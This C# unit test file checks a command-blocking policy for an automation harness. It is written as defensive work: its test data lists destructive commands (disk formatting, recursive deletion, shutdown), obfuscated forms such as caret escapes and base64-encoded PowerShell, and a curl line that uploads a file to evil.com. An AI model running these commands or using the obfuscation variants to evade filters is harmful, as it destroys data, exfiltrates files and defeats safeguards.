using SystemHarness.Windows;

namespace SystemHarness.Tests.Shell;

[Trait("Category", "CI")]
public class CommandPolicyTests
{
    [Fact]
    public void DefaultPolicy_BlocksFormat()
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        var ex = Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("format", "C: /FS:NTFS", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
        Assert.Contains("blocked", ex.Message, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void DefaultPolicy_BlocksShutdown()
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("shutdown", "/s /t 0", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
    }

    [Fact]
    public void DefaultPolicy_BlocksRmRf()
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        var ex = Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("rm -rf /tmp/important", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
        Assert.Contains("blocked", ex.Message, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void DefaultPolicy_BlocksDelRecursive()
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("del /S C:\\temp\\*", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
    }

    [Fact]
    public void DefaultPolicy_BlocksRegDelete()
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("reg delete HKCU\\Software\\Test /f", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
    }

    [Fact]
    public void DefaultPolicy_BlocksDiskpart()
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("diskpart", "/s script.txt", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
    }

    [Fact]
    public async Task DefaultPolicy_AllowsSafeCommands()
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        var result = await shell.RunAsync("cmd", "/C echo hello", ct: TestContext.Current.CancellationToken);
        Assert.True(result.Success);
        Assert.Contains("hello", result.StdOut);
    }

    [Fact]
    public async Task DefaultPolicy_AllowsDir()
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        var result = await shell.RunAsync("dir", ct: TestContext.Current.CancellationToken);
        Assert.True(result.Success);
    }

    [Fact]
    public void CustomPolicy_BlocksCustomPattern()
    {
        var policy = new CommandPolicy()
            .BlockPattern(@"curl\s+.*--upload");

        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("curl --upload-file data.txt http://evil.com", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
    }

    [Fact]
    public void CustomPolicy_BlocksCustomProgram()
    {
        var policy = new CommandPolicy()
            .BlockProgram("notepad");

        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("notepad.exe", "test.txt", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
    }

    [Fact]
    public void EmptyPolicy_AllowsEverything()
    {
        var policy = new CommandPolicy();
        // No violation for any command
        Assert.Null(typeof(CommandPolicy)
            .GetMethod("CheckViolation", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic)!
            .Invoke(policy, ["format", "C:"]));
    }

    [Fact]
    public void ExceptionContainsBlockedCommand()
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        var ex = Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("shutdown", "/s /t 0", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
        Assert.Equal("shutdown /s /t 0", ex.BlockedCommand);
    }

    // --- Edge case tests (cycle 227) ---

    [Fact]
    public void FullPath_ProgramBlocked_AfterNormalization()
    {
        var policy = CommandPolicy.CreateDefault();
        // Path.GetFileNameWithoutExtension("C:\\Windows\\System32\\format.exe") → "format"
        var result = CheckViolation(policy, @"C:\Windows\System32\format.exe", "D:");
        Assert.NotNull(result);
        Assert.Contains("format", result, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void CaseInsensitive_ProgramBlocked()
    {
        var policy = CommandPolicy.CreateDefault();
        // HashSet uses OrdinalIgnoreCase — "FORMAT" should match "format"
        var result = CheckViolation(policy, "FORMAT", "C:");
        Assert.NotNull(result);
    }

    [Fact]
    public void FluentChaining_BothBlocksWork()
    {
        var policy = new CommandPolicy()
            .BlockProgram("dangerous")
            .BlockPattern(@"--force-delete");

        Assert.NotNull(CheckViolation(policy, "dangerous", ""));
        Assert.NotNull(CheckViolation(policy, "cleanup", "--force-delete all"));
        Assert.Null(CheckViolation(policy, "safe-tool", "--verbose"));
    }

    [Fact]
    public void DefaultPolicy_BlocksReboot()
    {
        var policy = CommandPolicy.CreateDefault();
        Assert.NotNull(CheckViolation(policy, "reboot", ""));
    }

    [Fact]
    public void DefaultPolicy_BlocksFdisk()
    {
        var policy = CommandPolicy.CreateDefault();
        Assert.NotNull(CheckViolation(policy, "fdisk", "/dev/sda"));
    }

    [Fact]
    public void DefaultPolicy_BlocksRdRecursive()
    {
        var policy = CommandPolicy.CreateDefault();
        Assert.NotNull(CheckViolation(policy, "cmd", "/C rd /s /q C:\\important"));
    }

    [Fact]
    public void DefaultPolicy_BlocksDdToDevice()
    {
        var policy = CommandPolicy.CreateDefault();
        Assert.NotNull(CheckViolation(policy, "dd", "if=/dev/zero of=/dev/sda bs=1M"));
    }

    [Fact]
    public void DefaultPolicy_BlocksMkfsPattern()
    {
        var policy = CommandPolicy.CreateDefault();
        // Blocked both as program ("mkfs") and as pattern ("mkfs.")
        Assert.NotNull(CheckViolation(policy, "mkfs", ""));
        Assert.NotNull(CheckViolation(policy, "bash", "-c mkfs.ext4 /dev/sda1"));
    }

    [Fact]
    public void DefaultPolicy_BlocksRawDiskWrite()
    {
        var policy = CommandPolicy.CreateDefault();
        Assert.NotNull(CheckViolation(policy, "echo", "data > /dev/sdb"));
    }

    [Fact]
    public void CheckViolation_AllowedCommand_ReturnsNull()
    {
        var policy = CommandPolicy.CreateDefault();
        Assert.Null(CheckViolation(policy, "cmd", "/C echo hello"));
        Assert.Null(CheckViolation(policy, "dir", ""));
        Assert.Null(CheckViolation(policy, "git", "status"));
    }

    [Fact]
    public void CheckViolation_BlockedProgram_MessageContainsProgramName()
    {
        var policy = CommandPolicy.CreateDefault();
        var result = CheckViolation(policy, "shutdown", "/s");
        Assert.NotNull(result);
        Assert.Contains("shutdown", result);
        Assert.Contains("blocked", result, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void CheckViolation_BlockedPattern_MessageContainsPattern()
    {
        var policy = new CommandPolicy().BlockPattern(@"reg\s+delete");
        var result = CheckViolation(policy, "reg", "delete HKLM\\Software\\Test");
        Assert.NotNull(result);
        Assert.Contains("pattern", result, StringComparison.OrdinalIgnoreCase);
    }

    // --- PolicyEnforcingShell edge cases (cycle 229) ---

    [Fact]
    public void PolicyEnforcingShell_NullInner_Throws()
    {
        Assert.Throws<ArgumentNullException>(
            () => new PolicyEnforcingShell(null!, CommandPolicy.CreateDefault()));
    }

    [Fact]
    public void PolicyEnforcingShell_NullPolicy_Throws()
    {
        Assert.Throws<ArgumentNullException>(
            () => new PolicyEnforcingShell(new WindowsShell(), null!));
    }

    [Fact]
    public void PolicyEnforcingShell_SingleArgRunAsync_WrapsAsCmd()
    {
        // Single-arg RunAsync wraps as "cmd.exe /C {command}" for pattern checking
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        // "reg delete" should be caught by pattern even via single-arg overload
        var ex = Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("reg delete HKCU\\Test /f", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
        Assert.Equal("reg delete HKCU\\Test /f", ex.BlockedCommand);
    }

    [Fact]
    public void CommandPolicyException_InheritsFromHarnessException()
    {
        var ex = new CommandPolicyException("test");
        Assert.IsAssignableFrom<HarnessException>(ex);
        Assert.IsAssignableFrom<Exception>(ex);
    }

    [Fact]
    public void CommandPolicyException_BlockedCommand_NullByDefault()
    {
        var ex = new CommandPolicyException("some violation");
        Assert.Null(ex.BlockedCommand);
        Assert.Equal("some violation", ex.Message);
    }

    [Fact]
    public void HarnessException_InnerException_Preserved()
    {
        var inner = new InvalidOperationException("root cause");
        var ex = new HarnessException("wrapper", inner);
        Assert.Equal("wrapper", ex.Message);
        Assert.Same(inner, ex.InnerException);
    }

    // --- 1-arg RunAsync BlockProgram bypass tests ---

    [Theory]
    [InlineData("format C:")]
    [InlineData("format C: /FS:NTFS")]
    [InlineData("shutdown /s /t 0")]
    [InlineData("diskpart /s script.txt")]
    [InlineData("reboot")]
    [InlineData("mkfs /dev/sda1")]
    [InlineData("fdisk /dev/sda")]
    public void SingleArgRunAsync_BlockedProgram_IsBlocked(string command)
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        var ex = Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync(command, ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
        Assert.Equal(command, ex.BlockedCommand);
        Assert.Contains("blocked", ex.Message, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void SingleArgRunAsync_CustomBlockedProgram_IsBlocked()
    {
        var policy = new CommandPolicy().BlockProgram("mytool");
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        var ex = Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("mytool --dangerous-flag", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
        Assert.Equal("mytool --dangerous-flag", ex.BlockedCommand);
    }

    [Fact]
    public void SingleArgRunAsync_RecursiveDeletion_IsNamedInTheMessage()
    {
        var policy = CommandPolicy.CreateDefault();
        var shell = new PolicyEnforcingShell(new WindowsShell(), policy);

        var ex = Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("del /S C:\\temp\\*", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
        Assert.Contains("Recursive 'del'", ex.Message, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void DefaultPolicy_BlocksAProgramChainedAfterAnAllowedOne()
    {
        var shell = new PolicyEnforcingShell(new WindowsShell(), CommandPolicy.CreateDefault());

        Assert.Throws<CommandPolicyException>(
            () => shell.RunAsync("dir & shutdown /s /t 0", ct: TestContext.Current.CancellationToken).GetAwaiter().GetResult());
    }

    [Theory]
    [InlineData("shutdown", "/s /t 0")]
    [InlineData(@"C:\Windows\System32\shutdown.exe", "/r")]
    [InlineData("cmd.exe", "/c shutdown /s")]
    [InlineData("powershell", "-Command \"format D:\"")]
    public async Task ProcessStart_BlockedProgram_IsRefusedBeforeStarting(string path, string arguments)
    {
        var inner = new RecordingProcessManager();
        var processes = new PolicyEnforcingProcessManager(inner, CommandPolicy.CreateDefault());

        await Assert.ThrowsAsync<CommandPolicyException>(
            () => processes.StartAsync(path, arguments, TestContext.Current.CancellationToken));
        await Assert.ThrowsAsync<CommandPolicyException>(
            () => processes.StartAsync(path, new ProcessStartOptions { Arguments = arguments }, TestContext.Current.CancellationToken));
        Assert.Equal(0, inner.Starts);
    }

    [Theory]
    [InlineData("notepad.exe", "notes.txt")]
    [InlineData("cmd.exe", "/c dir /s")]
    [InlineData("git", "log --format=%H")]
    public async Task ProcessStart_AllowedProgram_Starts(string path, string arguments)
    {
        var inner = new RecordingProcessManager();
        var processes = new PolicyEnforcingProcessManager(inner, CommandPolicy.CreateDefault());

        await processes.StartAsync(path, arguments, TestContext.Current.CancellationToken);

        Assert.Equal(1, inner.Starts);
    }

    [Fact]
    public void WindowsHarness_WithPolicy_GuardsProcessStarts()
    {
        using var harness = new WindowsHarness(new HarnessOptions { CommandPolicy = CommandPolicy.CreateDefault() });

        Assert.IsType<PolicyEnforcingProcessManager>(harness.Process);
    }

    private sealed class RecordingProcessManager : IProcessManager
    {
        public int Starts { get; private set; }

        public Task<ProcessInfo> StartAsync(string path, string? arguments = null, CancellationToken ct = default)
        {
            Starts++;
            return Task.FromResult(new ProcessInfo { Pid = 1, Name = path });
        }

        public Task<ProcessInfo> StartAsync(string path, ProcessStartOptions options, CancellationToken ct = default)
            => StartAsync(path, options.Arguments, ct);

        public Task KillAsync(int pid, CancellationToken ct = default) => Task.CompletedTask;
        public Task KillByNameAsync(string name, CancellationToken ct = default) => Task.CompletedTask;
        public Task<IReadOnlyList<ProcessInfo>> ListAsync(string? filter = null, CancellationToken ct = default)
            => Task.FromResult<IReadOnlyList<ProcessInfo>>([]);
        public Task<bool> IsRunningAsync(string name, CancellationToken ct = default) => Task.FromResult(false);
    }

    // A shell host's command part is checked; what it hands to a script is the script's data
    [Theory]
    [InlineData("pwsh", "-File \"/plugins/p/run.ps1\" format shutdown")]
    [InlineData("pwsh", "-NoProfile -ExecutionPolicy Bypass -File run.ps1 format")]
    [InlineData("pwsh", "-f run.ps1 shutdown")]
    [InlineData("pwsh", "run.ps1 format")]
    [InlineData("cmd", "/C run.cmd shutdown")]
    [InlineData("powershell", "-File C:\\plugins\\run.ps1 shutdown")]
    [InlineData("powershell", "run.ps1 format")]
    [InlineData("bash", "run.sh format shutdown")]
    [InlineData("sh", "-e ./run.sh shutdown")]
    [InlineData("bash", "-o pipefail run.sh format")]
    public void ShellHost_ScriptArguments_AreData(string host, string arguments) =>
        Assert.Null(CheckViolation(CommandPolicy.CreateDefault(), host, arguments));

    [Theory]
    [InlineData("pwsh", "-Command \"format\"")]
    [InlineData("pwsh", "-NoProfile -c \"Get-Date; shutdown /s\"")]
    [InlineData("powershell", "Get-ChildItem; shutdown /s")]
    [InlineData("pwsh", "-ExecutionPolicy Bypass -Command shutdown")]
    [InlineData("cmd", "/c echo hi & format C:")]
    [InlineData("bash", "-c \"ls; shutdown now\"")]
    [InlineData("bash", "-o pipefail -c \"shutdown now\"")]
    [InlineData("sh", "-lc reboot")]
    [InlineData("wsl", "shutdown now")]
    public void ShellHost_CommandPart_IsChecked(string host, string arguments) =>
        Assert.NotNull(CheckViolation(CommandPolicy.CreateDefault(), host, arguments));

    [Fact]
    public void ShellHost_EncodedCommand_IsDecodedAndChecked()
    {
        var encoded = Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes("Get-Date; shutdown /s"));

        Assert.NotNull(CheckViolation(CommandPolicy.CreateDefault(), "pwsh", $"-NoProfile -EncodedCommand {encoded}"));
        Assert.NotNull(CheckViolation(CommandPolicy.CreateDefault(), "powershell", $"-ec {encoded}"));
    }

    // The reporter's repro through the enforcing shell: the script run reaches the inner shell, the command run does not
    [Fact]
    public async Task PolicyShell_RunsAScriptWithDataArguments_AndRefusesTheSameWordAsACommand()
    {
        var inner = new RecordingShell();
        var shell = new PolicyEnforcingShell(inner, CommandPolicy.CreateDefault());
        var ct = TestContext.Current.CancellationToken;

        await shell.RunAsync("pwsh", "-File run.ps1 format", ct: ct);
        await Assert.ThrowsAsync<CommandPolicyException>(() => shell.RunAsync("pwsh", "-Command \"format\"", ct: ct));
        await Assert.ThrowsAsync<CommandPolicyException>(() => shell.RunAsync("cmd", "/c echo hi & format", ct: ct));

        Assert.Equal(1, inner.Runs);
    }

    private sealed class RecordingShell : IShell
    {
        public int Runs { get; private set; }

        public Task<ShellResult> RunAsync(string command, ShellOptions? options = null, CancellationToken ct = default) =>
            throw new NotSupportedException("the facts here run a program with arguments");

        public Task<ShellResult> RunAsync(string program, string arguments, ShellOptions? options = null, CancellationToken ct = default)
        {
            Runs++;
            return Task.FromResult(new ShellResult { ExitCode = 0, StdOut = string.Empty, StdErr = string.Empty, Elapsed = TimeSpan.Zero });
        }
    }

    private static string? CheckViolation(CommandPolicy policy, string program, string arguments)
    {
        return (string?)typeof(CommandPolicy)
            .GetMethod("CheckViolation", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic)!
            .Invoke(policy, [program, arguments]);
    }

    // --- The default policy reads commands and switches, not phrases ---

    private static string? Default(string command) =>
        (string?)typeof(CommandPolicy)
            .GetMethod("CheckLine", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic)!
            .Invoke(CommandPolicy.CreateDefault(), [command]);

    [Theory]
    [InlineData("del /s c:\\x")]
    [InlineData("del /q /s c:\\x")]
    [InlineData("del c:\\x\\* /f /s")]
    [InlineData("del/s/q c:\\x")]
    [InlineData("del c:\\x\\*/s")]
    [InlineData("erase /q /s c:\\x")]
    [InlineData("rd /q /s c:\\x")]
    [InlineData("rd c:\\x /s /q")]
    [InlineData("rd/s/q c:\\x")]
    [InlineData("rmdir /s /q c:\\x")]
    [InlineData("rmdir /q/s c:\\x")]
    [InlineData("RMDIR /S c:\\x")]
    [InlineData("@rd /s x")]
    [InlineData("r^d /s x")]
    [InlineData("echo hi & rd /q /s x")]
    [InlineData("if exist x rd /q /s x")]
    [InlineData("for /d %i in (*) do rd /q /s %i")]
    [InlineData("(rd /q /s x)")]
    [InlineData("\"rd /q /s x\"")]
    [InlineData("\"\"c:\\a b\\x.exe\" & rd /q /s x\"")]
    [InlineData("cmd /d /c \"rd /q /s x\"")]
    [InlineData("start \"\" /wait shutdown /s")]
    [InlineData("powershell -Command \"Remove-Item x -Recurse -Force\"")]
    [InlineData("powershell -NoProfile -Command Remove-Item -Force -Recurse x")]
    [InlineData("pwsh -c \"ri x -r\"")]
    [InlineData("pwsh -c \"rm x -rec -fo\"")]
    [InlineData("pwsh -c \"rmdir x -Recurse\"")]
    [InlineData("pwsh -c \"del x -Recurse:$true\"")]
    [InlineData("pwsh -c \"rd x -Recurse\"")]
    [InlineData("pwsh -c \"erase -Path x -Recurse\"")]
    [InlineData("pwsh -c \"& { Remove-Item x -Recurse }\"")]
    [InlineData("pwsh -c \"Remove-It`em x -Recurse\"")]
    [InlineData("pwsh -c \"& 'Remove-Item' x -Recurse\"")]
    [InlineData("pwsh -c \"$r = Remove-Item x -Recurse\"")]
    [InlineData("pwsh -c \"Get-ChildItem x -Recurse | Remove-Item -Force\"")]
    [InlineData("pwsh -c \"gci x -r | ForEach-Object { Remove-Item $_ }\"")]
    [InlineData("pwsh -c \"Format-Volume -DriveLetter D\"")]
    [InlineData("pwsh -c \"Get-Disk 1 | Clear-Disk -RemoveData\"")]
    [InlineData("pwsh -c \"Remove-Partition -DriveLetter D\"")]
    [InlineData("pwsh -c \"Restart-Computer\"")]
    [InlineData("bash -c \"rm -r x\"")]
    [InlineData("bash -c \"rm --recursive x\"")]
    [InlineData("bash -c 'cd x; rm -rf y'")]
    [InlineData("bash -c \"sudo rm -fr x\"")]
    [InlineData("wsl -d Ubuntu rm -rf x")]
    [InlineData("ssh host \"rm -rf x\"")]
    [InlineData("docker run alpine rm -rf /data")]
    [InlineData("reg.exe delete HKCU\\x /f")]
    [InlineData("pwsh -ep bypass -c \"Remove-Item x -Recurse -Force\"")]
    [InlineData("powershell -ep bypass -w hidden -c \"Restart-Computer\"")]
    [InlineData("powershell -Command \"Remove-Item (Join-Path $dir 'bin') -Recurse -Force\"")]
    [InlineData("pwsh -c \"Remove-Item ${env:TEMP}\\x -Recurse\"")]
    [InlineData("rd C:\\data\\{1234}\\x /s /q")]
    [InlineData("del C:\\logs\\a(1)\\* /s")]
    [InlineData("pwsh -c \"gci x -r | sort { $_.FullName.Length } -Descending | ri\"")]
    [InlineData("pwsh -c \"gci x -r 2>&1 | ri\"")]
    [InlineData("pwsh -c \"(gci x -r) | ri\"")]
    [InlineData("start \"\" \"C:\\Windows\\System32\\shutdown.exe\" /s")]
    [InlineData("call \"C:\\Windows\\System32\\format.com\" D:")]
    [InlineData("powershell -c \"Start-Process 'shutdown' -ArgumentList '/s'\"")]
    [InlineData("shutdown/r/t 0")]
    [InlineData("format/q D:")]
    [InlineData("cmd /d/c \"shutdown /s\"")]
    [InlineData("cmd/c shutdown /s")]
    [InlineData("if not exist x shutdown /s")]
    [InlineData("if \"%a%\"==\"b\" shutdown /s")]
    [InlineData("if 1 EQU 1 shutdown /s")]
    [InlineData("bash -c \"sudo -u root shutdown now\"")]
    [InlineData("forfiles /p x /c \"cmd /c rd /s /q @path\"")]
    [InlineData("pwsh -c \"iex 'Remove-Item x -Recurse'\"")]
    [InlineData("bash -c \"if true; then rm -rf x; fi\"")]
    [InlineData("bash -c \"find . -name x -exec rm -rf {} +\"")]
    [InlineData("bash -c \"X=1 rm -rf x\"")]
    [InlineData("docker exec web rm -rf /data")]
    [InlineData("ssh -p 22 host shutdown now")]
    [InlineData("for /f %i in (list.txt) do rd /s /q %i")]
    [InlineData("pwsh -c \"if ($x) { Remove-Item x -Recurse }\"")]
    [InlineData("pwsh -c \"Get-ChildItem x -Recurse |\nRemove-Item -Force\"")]
    public void DefaultPolicy_BlocksADeletion_HoweverItIsWritten(string command) => Assert.NotNull(Default(command));

    [Theory]
    [InlineData("del c:\\x\\a.txt")]
    [InlineData("del /q c:\\x\\s")]
    [InlineData("del c:/data/s")]
    [InlineData("rd c:\\empty")]
    [InlineData("dir /s c:\\x")]
    [InlineData("dotnet format --verify-no-changes")]
    [InlineData("git commit -m \"stop calling rm -rf and format\"")]
    [InlineData("findstr /s \"rd /s /q\" *.cmd")]
    [InlineData("echo \"shutdown\"")]
    [InlineData("reg query HKCU\\Software\\delete")]
    [InlineData("pwsh -c \"Remove-Item x\"")]
    [InlineData("pwsh -c \"Get-ChildItem x -Recurse; Remove-Item y\"")]
    [InlineData("pwsh -c \"Get-ChildItem x -Recurse | Select-Object Name\"")]
    [InlineData("pwsh -c \"Write-Output 'Remove-Item x -Recurse'\"")]
    [InlineData("pwsh -c \"Get-Date | Format-List\"")]
    [InlineData("pwsh -File clean.ps1 -Recurse")]
    [InlineData("bash -c \"rm x.txt\"")]
    [InlineData("robocopy a b /s")]
    [InlineData("del a.tmp & dir /s")]
    [InlineData("del old.log && robocopy a b /s")]
    [InlineData("rd build & xcopy a b /s /e")]
    [InlineData("bash -c 'git commit -m \"remove rm -rf\"'")]
    [InlineData("wsl git commit -m \"fix: format dates\"")]
    [InlineData("ssh host grep -r \"shutdown\" /etc")]
    [InlineData("pwsh -c \"rm x.txt -ErrorAction SilentlyContinue\"")]
    [InlineData("pwsh -c \"rm x.txt -Force -Verbose\"")]
    [InlineData("call npm run format")]
    [InlineData("bash -c \"CI=true npm run format\"")]
    [InlineData("pwsh -c \"$out = dotnet format\"")]
    [InlineData("if exist x npm run format")]
    [InlineData("docker rm -f web")]
    [InlineData("git rm -r --cached bin")]
    [InlineData("docker compose rm -f web")]
    [InlineData("format/run.cmd")]
    [InlineData("pwsh -c \"Get-ChildItem x -Recurse | Where-Object { $_.Length -gt 1 }; Remove-Item y\"")]
    [InlineData("")]
    public void DefaultPolicy_AllowsWhatOnlyLooksLikeADeletion(string command) => Assert.Null(Default(command));

    [Theory]
    [InlineData("rmdir", "/q /s c:\\x")]
    [InlineData("git", "commit -m \"rm -rf\"")]
    public void DefaultPolicy_ReadsAProgramsArgumentsTheSameWay(string program, string arguments) =>
        Assert.Equal(program == "git", CheckViolation(CommandPolicy.CreateDefault(), program, arguments) is null);

    [Theory]
    [InlineData("\"")]
    [InlineData("\"\" \"\"")]
    [InlineData("a\0b<>|?*")]
    [InlineData("rd ^")]
    [InlineData("pwsh -c \"(((({{{{\"")]
    public void DefaultPolicy_ReadsOddInputWithoutFailing(string command) => Default(command);

    [Fact]
    public void DefaultPolicy_ReadsLongNestedInputInTime()
    {
        var nested = string.Concat(Enumerable.Repeat("a(b{", 20_000));
        var watch = System.Diagnostics.Stopwatch.StartNew();

        Default($"pwsh -c {nested}");
        Default(string.Concat(Enumerable.Repeat("sudo ", 20_000)));
        Default(string.Concat(Enumerable.Repeat("a & ", 20_000)));
        Default("git " + string.Concat(Enumerable.Repeat("rm -r ", 20_000)));
        Default(string.Concat(Enumerable.Repeat(":(){ ", 20_000)));

        Assert.True(watch.Elapsed < TimeSpan.FromSeconds(10), $"took {watch.Elapsed}");
    }

    [Fact]
    public void AnEmptyPolicy_BlocksNoDeletion() =>
        Assert.Null(CheckViolation(new CommandPolicy(), "cmd.exe", "/C rd /s /q x"));

    [Fact]
    public void DefaultPolicy_ReadsAnEncodedCommand()
    {
        var encoded = Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes("Remove-Item x -Force -Recurse"));

        Assert.NotNull(Default($"powershell -enc {encoded}"));
    }
}
